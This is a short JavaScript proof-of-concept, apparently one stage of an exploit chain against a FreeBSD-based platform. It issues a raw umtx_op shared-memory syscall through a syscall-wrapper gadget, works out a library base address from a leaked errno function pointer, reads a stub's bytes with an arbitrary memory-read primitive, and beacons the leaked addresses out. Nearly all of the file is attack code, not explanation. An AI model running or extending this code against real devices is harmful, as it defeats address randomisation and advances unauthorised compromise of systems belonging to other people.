// Minimal stub reader.
//
// poc_run stays the known-good one-call chain (raw SHM create + errno).
// poc_finish reads only the 32-byte lk_close stub and flushes the LK_STUB
// beacon immediately, before any scan. The scan is deferred to a later run
// once we know the exact stub encoding and stride.

function poc_run() {
  const key = malloc(8);
  return [
    {
      rax: SYSCALL.umtx_op,
      address: native_context.targets.syscall_wrapper,
      args: [0, 25, 1, key, 0],
      tag: 'umtx_shm_creat_raw',
    },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}

function poc_finish() {
  const base = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const start = base + OFFSETS.lk_close;
  try {
    const lk = read_memory(start, 32, 'LK_STUB');
    beacon('LK_STUB', `base=0x${hex64(base)}|lk=0x${hex64(start)}|hex=${hex_bytes(lk)}`);
  } catch (error) {
    beacon('LK_STUB', 'err=' + String((error && error.message) || error).slice(0, 60));
  }
  flush_beacons();
}
